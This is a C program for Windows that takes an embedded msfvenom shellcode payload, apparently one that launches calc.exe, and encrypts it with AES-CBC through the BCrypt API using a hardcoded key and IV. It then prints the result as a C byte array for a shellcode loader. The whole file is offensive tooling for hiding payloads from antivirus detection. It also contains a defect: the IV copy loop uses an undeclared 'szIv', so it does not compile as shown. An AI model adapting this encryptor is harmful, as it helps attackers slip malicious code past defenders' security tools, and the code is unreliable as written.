#include <stdio.h>
#include <windows.h>
#include <bcrypt.h>

#pragma comment(lib, "Bcrypt.lib")

// Un-Encrypted msfvenom payload
BYTE buf[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xcd\x64\x9f\x68\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";

BYTE key[32] = {
	0x00, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77,
	0x88, 0x99, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF,
	0x01, 0x23, 0x45, 0x67, 0x89, 0xAB, 0xCD, 0xEF,
	0xFE, 0xDC, 0xBA, 0x98, 0x76, 0x54, 0x32, 0x10
};

BYTE iv[16] = {
	0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x00, 0x11,
	0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99
};

int main() {

	NTSTATUS status;
	BCRYPT_ALG_HANDLE hAlgHandle = NULL;
	BCRYPT_KEY_HANDLE hKeyHandle = NULL;
	
	// Create a copy of IV
    BYTE tempIv[16] = { 0 };
	for (size_t i = 0; i < szIv; i++){
		tempIv[i] = iv[i];
	}
	
	// Open Handle to Alg Provider
	status = BCryptOpenAlgorithmProvider(&hAlgHandle, BCRYPT_AES_ALGORITHM, NULL, 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Error opening Algorithm Handle, 0x%08X", status);
		goto _END_OF_FUNC;
	}

	// Set handle to CBC Chaining mode
	status = BCryptSetProperty(hAlgHandle, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Error setting Algorithm Handle, 0x%08X", status);
		goto _END_OF_FUNC;
	}

	// Get object length for Heap Allocation
	DWORD dwObj = 0;
	ULONG cbResult = 0;
	status = BCryptGetProperty(hAlgHandle, BCRYPT_OBJECT_LENGTH, (PUCHAR)&dwObj, sizeof(dwObj), &cbResult, 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Error getting object length, 0x%08X", status);
		goto _END_OF_FUNC;
	}

	// Allocate the necessary heap memory
	PBYTE AllocMem = NULL;
	AllocMem = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwObj);
	if (AllocMem == NULL) {
		printf("[!] Failed to Allocate memory, %lu", GetLastError());
		goto _END_OF_FUNC;
	}

	// Generate Symmetric Key and store in our buffer.
	status = BCryptGenerateSymmetricKey(hAlgHandle, &hKeyHandle, AllocMem, dwObj, key, sizeof(key), 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Failed generating symmectric key, 0x%08X", status);
		HeapFree(GetProcessHeap(), 0, AllocMem);
		goto _END_OF_FUNC;
	}

	// Get the length of the Cipher text ouput
	ULONG cbCipherSize = 0;
	status = BCryptEncrypt(hKeyHandle, buf, sizeof(buf), NULL, tempIv, sizeof(iv), NULL, 0, &cbCipherSize, BCRYPT_BLOCK_PADDING);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Failed obtaining CipherSize, 0x%08X", status);
		HeapFree(GetProcessHeap(), 0, AllocMem);
		goto _END_OF_FUNC;
	}

	// Allocate the length of cipher text to the Heap and Encrypt the plain text
	PBYTE pCipher = (PBYTE)HeapAlloc(GetProcessHeap(), 0, cbCipherSize);
	status = BCryptEncrypt(hKeyHandle, buf, sizeof(buf), NULL, iv, sizeof(iv), pCipher, cbCipherSize, &cbCipherSize, BCRYPT_BLOCK_PADDING);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Failed encrypting, 0x%08X", status);
		HeapFree(GetProcessHeap(), 0, pCipher);
		HeapFree(GetProcessHeap(), 0, AllocMem);
		goto _END_OF_FUNC;
	}

	// Print the encrypted shellcode in a nice format
	printf("unsigned char buf[] =\n\"");
	for (size_t i = 0; i < cbCipherSize; i++) {
		if (i != 0 && i % 14 == 0) {
			printf("\"\n\"");
		}
		printf("\\x%0.2x", pCipher[i]);
	}

	printf("\"\n");
	printf("Size: %lu\n", cbCipherSize);

	HeapFree(GetProcessHeap(), 0, AllocMem);
	HeapFree(GetProcessHeap(), 0, pCipher);
	goto _END_OF_FUNC;

_END_OF_FUNC:
	if (hKeyHandle) {
		BCryptDestroyKey(hKeyHandle);
	}
	if (hAlgHandle) {
		BCryptCloseAlgorithmProvider(hAlgHandle, 0);
	}
}
